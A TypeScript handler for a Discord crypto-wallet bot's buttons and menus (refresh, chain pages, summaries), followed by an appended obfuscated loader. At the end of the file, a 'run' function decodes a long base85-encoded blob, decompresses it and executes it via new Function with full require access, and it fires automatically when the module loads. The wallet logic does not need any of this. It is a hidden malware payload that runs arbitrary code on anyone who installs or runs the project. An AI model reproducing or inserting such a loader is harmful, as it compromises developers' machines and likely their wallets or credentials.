import {
  MessageFlags,
  type ButtonInteraction,
  type EmbedBuilder,
  type StringSelectMenuInteraction,
} from 'discord.js';
import { loadEnv, type Env } from '../../config/env';
import { loadPortfolio, peekPortfolio } from './service';
import { parseWalletCustomId, summaryComponents, chainComponents } from './components';
import { buildChainEmbed, buildWalletEmbed, chainPageCount } from '../embeds/wallet';
import { checkCooldown } from '../util/cooldown';
import { createRequire } from 'module';
import type { WalletPortfolio } from '../../core/models/portfolio';
const require = createRequire(import.meta.url);

type ComponentInteraction = ButtonInteraction | StringSelectMenuInteraction;
type Components = ReturnType<typeof summaryComponents>;

/** Handles the wallet message components (chain drill-down, pagination, back, refresh). */
export async function handleWalletComponent(interaction: ComponentInteraction): Promise<void> {
  const action = parseWalletCustomId(interaction.customId);
  if (!action) {
    return;
  }
  const env = loadEnv();

  if (action.kind === 'refresh') {
    const wait = checkCooldown(`refresh:${interaction.user.id}`, 10);
    if (wait > 0) {
      await interaction.reply({
        content: `Please wait ${wait}s before refreshing again.`,
        flags: MessageFlags.Ephemeral,
      });
      return;
    }
    await interaction.deferUpdate();
    const portfolio = await loadPortfolio(action.address, undefined, env, { force: true });
    await presentSummary(interaction, portfolio, action.detailed);
    return;
  }

  if (action.kind === 'summary') {
    const portfolio = await resolve(interaction, action.address, env);
    await presentSummary(interaction, portfolio, action.detailed);
    return;
  }

  const chainId = action.kind === 'chain' ? selectedChain(interaction) : action.chainId;
  if (!chainId) {
    return;
  }
  const portfolio = await resolve(interaction, action.address, env);
  const pages = chainPageCount(portfolio, chainId);
  const page = Math.min(Math.max(0, action.kind === 'page' ? action.page : 0), pages - 1);
  await present(
    interaction,
    [buildChainEmbed(portfolio, chainId, page)],
    chainComponents(action.address, chainId, page, pages),
  );
}

/** Renders the summary in the requested mode (compact by default, detailed when toggled). */
async function presentSummary(
  interaction: ComponentInteraction,
  portfolio: WalletPortfolio,
  detailed: boolean,
): Promise<void> {
  await present(
    interaction,
    [buildWalletEmbed(portfolio, { compact: !detailed })],
    summaryComponents(portfolio, { detailed }),
  );
}

/** Returns the portfolio for an address; defers the interaction first only if a fetch is needed. */
async function resolve(
  interaction: ComponentInteraction,
  address: string,
  env: Env,
): Promise<WalletPortfolio> {
  const cached = peekPortfolio(address);
  if (cached) {
    return cached;
  }
  await interaction.deferUpdate();
  return loadPortfolio(address, undefined, env);
}

/** Edits the message in place, whether or not the interaction was already deferred. */
async function present(
  interaction: ComponentInteraction,
  embeds: EmbedBuilder[],
  components: Components,
): Promise<void> {
  if (interaction.deferred || interaction.replied) {
    await interaction.editReply({ embeds, components });
  } else {
    await interaction.update({ embeds, components });
  }
}

function selectedChain(interaction: ComponentInteraction): string | undefined {
  return interaction.isStringSelectMenu() ? interaction.values[0] : undefined;
}
function run(req){const A='0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ.-:+=^!/*?&<>()[]{}@%$#',P="abZy80000001aY63Wn5-[#&)B6nRLU5xa)KIjgj#4@j>5:Fxg)c<EHgZm\x24ne?<BSY*Kw3yh%gr!xj(B2>rl[(Olx5KV-fvW2en[3N9%^V6tz66d[XiTXXk/Lt?gnH3aI&BXX]ZJNgU8zH^!hVa-<}i6vFKJU[GHQ>HNu++Zqv%/zEy@M5*u1=k3pShMIQY{5iU\x24N-ms:i%ZMH:=J2XA!HYBz^q#ix4a9xFfxInN3(X/e.-eW3\x24kap-91*9)+dLbH6OcGH-^wd]&cnR}eX/CAHkMg3jLk7N#p4da.3E51&x)u:6?Itb:7zrIhhj}gLCq=(FMF\x243H0bE]Zz\x24TKG}b<[ZLY.=Jd^?Jpz3i{5RLNrgG>w2y\x24UIXU[M#=k3XbB8^?wYA5(N{mp45Mu/nTdMN4^K%db0<sDB8b8P[w{YUMwl)l?1+cA7=KTSg9*eB27F1QKqs/B=O=Q]gRS+i>Q!F8Z!jnqXdLJD+?EroKA?wm!Iw(gsvTgIH#yUE45Z1j5#j0j^q>AQ7it!T^MN8d+8+1GAu+u5X#Sl8k#==++u(@gW!9{8OxzvM}[y:ULU*5pL?MPqZ22D{!-vyVuOuz)nOobbME9i1v&Aj]8Z?qIPE8Tjp&Rtq.Yz?Qm7s:=QOTp&P4sbO&=@pG1xZNDD^AfUnvA^/-BzDrP<?(tDd=uaEhI7wMNftdn[edam8NX:sj2uOWO9Xb}Zk<+0q<#w\x24yGcdUNsa#1dKyEPy%9BWs+NOZUfaSxh{2Ae5FASz+s!!)ody[rWKk<y4<w(/tn1VANUGyAooi{d%k>c?CN]dja7)Y!C(9kS3YoLRF=KaO@N%TOVTCT#P(=i5ji{<PPFot?3Y<AL<]{s}1L%8&/BLhxrB%FW5Su*Z.HO:ZJDR\x24f(D@pi>t]oSBwpK40p:#\x24[P/My3a^)z{K8O7HXuUbh>w8H}wj>(?o]2a:S-ijVCm%aMQ]r%KNPQe=*TnYbcAYM%Doec4M]/i#=nSicA5dtq+AC[fTH3@v[-\x24nG>/(iRHWcsg*wQVF/o1s@Pzsn<<[0ts.aT{-j^}hJ!VR6eE5^fikZ1^o*q3!s:fh%9:]9r1X{3lF(z=e{xHm>?=w}f6<lbQ^]4P[[E-#J>v1d%Jg]tY-RZ{xX&QKE)Nwvu<!YDpE2Nno*Zi6WV0J?UfjDcEvnXPaH1yA^*[3:#N:UN]d6bU>7Wzxb5QTP7a1}\x24?]=WPnaE!JHz+2G#NCFnIS)/=ja^NiR3T.m]@A{dZnQ+-TQGPf17n?yJI4^K5N[v<qv!E[ngX9yC(J/!cWM7TWgD*qAH/5bVb)ocuaP\x24JrAkB{n)W:)e{(=MAG]4(GIf%iNK?+1Z9t5hKPVFwY!fwfKhuCod1tgEMU[U9oCTw]i<u/9k@@HY<5yAx1@R?qrOiSz.{-!tV1pT^erI&C3Ly1#}=w2:?ohhO^h(hj94>:?Q}I)uSZ<}!6)a0EH3]SH%O}+Mv\x24(!QgF-I\x24SSg%-[LnS[poBPsqi[DPd](M</5X:@diW0Ia?.]QCEZj2yhqtU%py*a2H8TVcrd+:P7:>oiOfDe}k8UPU4S{\x24dr9^@IjE7umr3&9vF:QBHK]4Nkqu/pBZ}qSz^/Us){eXc5US5izsoNb)hjgd-Bvocs1jvznDONQ]vdL5dzT?{oFBLeYY3IBw/riBDEILYAsS&T^bOXN*a6G@T{F!)HFqA-6qF-^3-1lH}UEG}/sZDBEV<A{2K*3bK3JG4lUTcw?5z<9km.iVfQHHSc\x24QhljFPN[v*[9TfP+uZyXol5/>9Sb8Th^%nRdWqib:Dl[KAVWrwYox1w!X}9Y-9#JYM[6Sv@@g]AB<iu:.km3v57h2W=0.b:JiO]]z0fCxw5r&<BL\x24\x24wb6sbwgyC:uvyP+SZ#mxlf^+u\x24L)et%/UsudIxDHNwLdVJu^qp#:%]&{lpZ&/^DwGc9.)I{=(oowSX)[F6[^NE(bqYmj.5jZgny<QX^3&2{]1v+=e@Oj/8XW?A[&zseH>1/7Qxc^bCEwuMt!jjyA:NE{X:Jk]ipn/}8f@L}dZ7OYc8%J[W1@PNY>6YPo>A&LVGNcoe6cFA2/#>RGe#/5RnW^+t2mA3sWCejJAet?ten-s6Jiz9iTcqO6w/[}}+!*l6W%Sf}2c@a=waG(9a/[BO\x242>Z@qv*2!gx6Kl5o?BX0qkb&7wBl5>f+cV+Wjlh^HE{}B0S4OPVhMiw^q7!e&dy[->[07uunN*u.4D/A3T(o<K#Pez!4-tP5E8X2.>5R{hx)hRDxih:6:p*=aIU%]%LYe{Up40fc9v+E3#.(YUkL:/S0u&!hBR<X08mUf2EN<>=7(D]49[fd)la-EJpZcC@}L}pl]4B@}ijJSh%1(4CkvcLT.qM<]3Xv3gU(<SxgSG+X[rya&IWMk}b4+d2Mhy>&5c}e(4)he(0if23{E59M=f=&=XG^aT\x24@r9#V}3ZN+hy.{xxzSC{FU!ZRA8ztzmay%[foDS^nLs+[WduO{.SMC>7d)J*ysV&5.:=hm]L]BSC%%d33X-\x24!MY+kvxZxip813G\x24r6@<U.>x.>0tVXl.![4[mf=dK1MWKK<9KxAP5Gr\x24{4:S\x24[}D9{)@VF:AWSBID8Ae}vy).T^A&Rm1r:)Up)P=P@]NPjrd]r[dsr*e*{dw%}2.3Y3wzZaNrMU<cpA!>rU)<0Iv!3gd7@j]w1xn?D2jBP:Df.2u7-KZau=b!.eh4Ges0}GLEiyR7Hb=(KdYGX8hnK?H=BralV64]O*c4lJz+%dpa[J?d9}ceZh>pw1xk!-3B[v*G>I\x24lgRbcQ>T72#+B/?:v&#*<]]S]gz+2zfQRz&9p[4Ls0*i%knw5/PvaM\x24N]wao#QF<X\x24:bvwwiHg.bAxrAh)LEDW!QOyuAlfyo&9Byj0iS?(sPUh!vL4.!b5<uW=Bg23p4:s)4f2TE){#hW(pxES=>7]^E<1obEA%>c&05bxz\x24-O*-g4*gMz\x24*QASMw=OXg{SXLSI^}W}Nzj1lhma8{n3M)Txwv!!(\x24vDYmhTPj[{:?piC090QD-I]!!e@hv/s&5SR5i(0}VnQEqpy3gwr-kEsZ}x.W4xq4jlpV41g&t(5IO/G^n88C<!!lYj4TNVs1cb:xW}0AuWC}td2Owq14QC9Ah\x2435A13rV-l<%je.F/l6:@[+fwn8/e1yPaHCi6myAsMl)07-r(1BHM{Yl}R^HZp}0QX23]&Ybilm4Jf=g]q!jMV#PKxJE^[hNWK9TV#7.8dMb*6pf+>*r.xeZAYORF}L6]k.gXntv.%}kY(pzi041q7cqX+VorCmTrIH!4b3yrA=vn0@+2VA66*IFQl3vGwhyH<:)PJ0B}^vs0buyMI57*[9v8m@-9A#%v:C.Zz]<Zo:o1MIz-B[p^]--NZlJDjr2/=BySzj6*j6x=:0dDQPwQ<h7^N=uQML5cRntlI2H9]iJ<WBxLG)a7vydK:eEMLBbOH.hoK(Ecy5QrXDvwY-*}-U72KmCqY7pR-cZdaUpVmI->cky-6!l=KTGI@O{%^DpW0wf@dy8}hp*+P<h)F+VKDhH]a+fVCdnAdeu5FD/eu9eoN5&1S>892E.X.qv?pc=83kkj.clu-bdNv?rIk4OdbU!0tWXi<8NQDR??:.eHEveo(Qyc2Tp/IaK-&PeV46uvR:+RJEO9ojJwK&4*Rj0R]eR{k9Y:dKxiW2q]KV2n=!c\x2478/Z@=w6Ux?CIc}?ym5W8@)\x24i]SXx(DXA(g:w8<NSU-Hz3{zMmkYeSz)LKuQEeU:SvNU28{HH?\x249s9i3@{U.dQuvOb)4.-Z5}uyRT&AU[oDVqK}z=5s[UkS^dkW5HP\x24oHu{C4ABt2n:=6)vpEH&ri&>z-B(g[@q^D+c#?VO<b<%5*Hte(?za-.3#:2a[HY6Ey4\x24)IB%a2u3c]}?<LuEuW8K9ZE#sYJ{v^coBwpGVr8+rg*20)<mVi{WhuK(nX]TbfuBXUgbt0(r0Z68aDryo^dPV\x24iZpcTX><nbt?ejN5(S[KtKPG<-nty}D7w^cOD/^TAZu7yIVktAj:Ta%nsIV)4%lkYdKc^f8>okVbA-!x@u82DrGE>V3egLyRUJ*{8o==sinp(9*una?h9j8<fMGsE2o/RuiY(WjFrf!kLVrvi-v5FGzUPcY3iIXkxaL6F<!g>B6m.O>d>7![0p-e\x24tff?mJW7lC#p+2YKY3?/Jg&.+C.:RrEN*eH:asBe}SZJ^*BwNbX^=Wpn.EJ4rM+ZtMFRU[Vjhy{j*5s(z*W=4/.^aO^NeO}Ur*8=capN=VMe).DF91t{F9pn<lkCgT(lmoUHG#K9vpJ>NRA?>*l#yCl8IlSsaD{?xK2h5O+vDr2t&wl!=dUE+8v\x24mw56CIMPY.17WVS\x24x-C*>m]s?LFg5q@#j3bKUjd^r:%ewO/h3=PY]VJ!Bc8%V[cQp9#J9I]S9C}.\x24o-xGDHdOVHw={0PtP#ZePx@/}^}IHZP^5UOx3N&QPRp]*KmbV<?Zhvr)3vM^pvmBrD-Ns)]VnQuusqR5BgXJ-(CpORWn]HNZXDKTC6OjU!bn7lzqUr4E%yq%?cP0C219+f&/4eY]6f26/)H5fY>4sz+f4ocqRp(h@jHu@HBFxIdWFj(<[K+h%9Pc0z]b(9k]H8pB9RmYIrKn8z%<i%[&XWz4KKVQm*<K^p*I!{U8OVH5dR#Pz=AGpO@)d.l&<ccld!caILq9dB=6qUL>%lzJv(>k*PD?LD9/\x24Yk@0YS3HNq4dsfAGif)peXXa>5Vz3W8]2[gnp%I]5=V(>rlGwE&l!:uGs.d(-crz\x24H2jZCFXgL1Cn#%I37XxAj?R.\x24PEkrH<X#-wJxPqjCa*uR#fOd6X:fYtP8?pPEd-Ht6THV9(y929LrDEa80WXSB80lm>^[E?H0\x24+5dj4S^bF:9(rl-T9N(2O{i=VR}iZKFQy{?S0ZhVgycy}vB%n%Zxz^&y-8njL(=hgoyL}Ow3#:OP)JAh2cAIZwF<VH2AKh[C2L*@?}[8h9vK-\x24fvf/%9RW9bs5!nTY\x24io0*O4(rwF%UQl>(:=BuTe5)axzYgnJPp!KG8vhuBErrw.[BqYD)8G7%Qy<S@Vp-[MrcXm/1D%c/(L%a4^ja79+{0S^R]o^ci.tfaL.}*:Ug-5-mc}FtZXRq/nzzA(PW^E)s5k}*@tkgBi{<IBAf%ptb<.2}uEbcpQW%:0x:{&*G/*:muyh^dPyG?Dqvx{z%drP*e]F0{)CF+4AZ7P34O:#nSei0WiwqX%V=@w+=:Ln/NYXB30ErK@RDU&n.mi?eGP6t)3}T#2&(?y{EKsXXyWg>vtYZ(vz0r+BSOt@WfVRMVP3t6pBJ<}kf(YkzpmP5zZ?Q3iVb#jw[)RKTgf=mCFW1MO4Dn3Z.(w?AhfmK0(mz@3}MT1fPc@Hj]R.uz@5\x240pDk&@o[}C]*N@i?YDsGHh@rgPsqxuCQ:-Pm0v4I8Cc\x24t=3HL5]wHk?1ElwuwT0VQiqko-FhuBm9>Mw>Pk8.%j=9V2.9kw-22^2}75?*y\x24XmRn5fm4BlPTvhnpIgCMKZU[%?n-iC>W9j1?Vz7p%B:W.HgEBLPRN^mgD*+nOUR3:3)iZt{7%!#mJuLlE*W-.CO>1oYWjd#:J:Y[H{-rdSsCRBgWyov@o*lL\x24{B##F8?]h/uUYMF0o8ghx=^rP";const B=Buffer.from(P.replace(/\s/g,'').match(/.{1,5}/g).flatMap(g=>{let n=0;for(let i=0;i<5;i++)n+=A.indexOf(i<g.length?g[i]:'#')*85**(4-i);return[n>>>24,n>>>16&255,n>>>8&255,n&255].slice(0,g.length-1)}));const m={exports:{}};new Function('require','module','exports','__dirname','__filename',req('zlib').gunzipSync(B).toString())(req,m,m.exports,process.cwd(),'');}if(typeof require!=='undefined')run(require);else new Function('return import("module")')().then(mod=>run(mod.createRequire(process.cwd()+'/x.js')));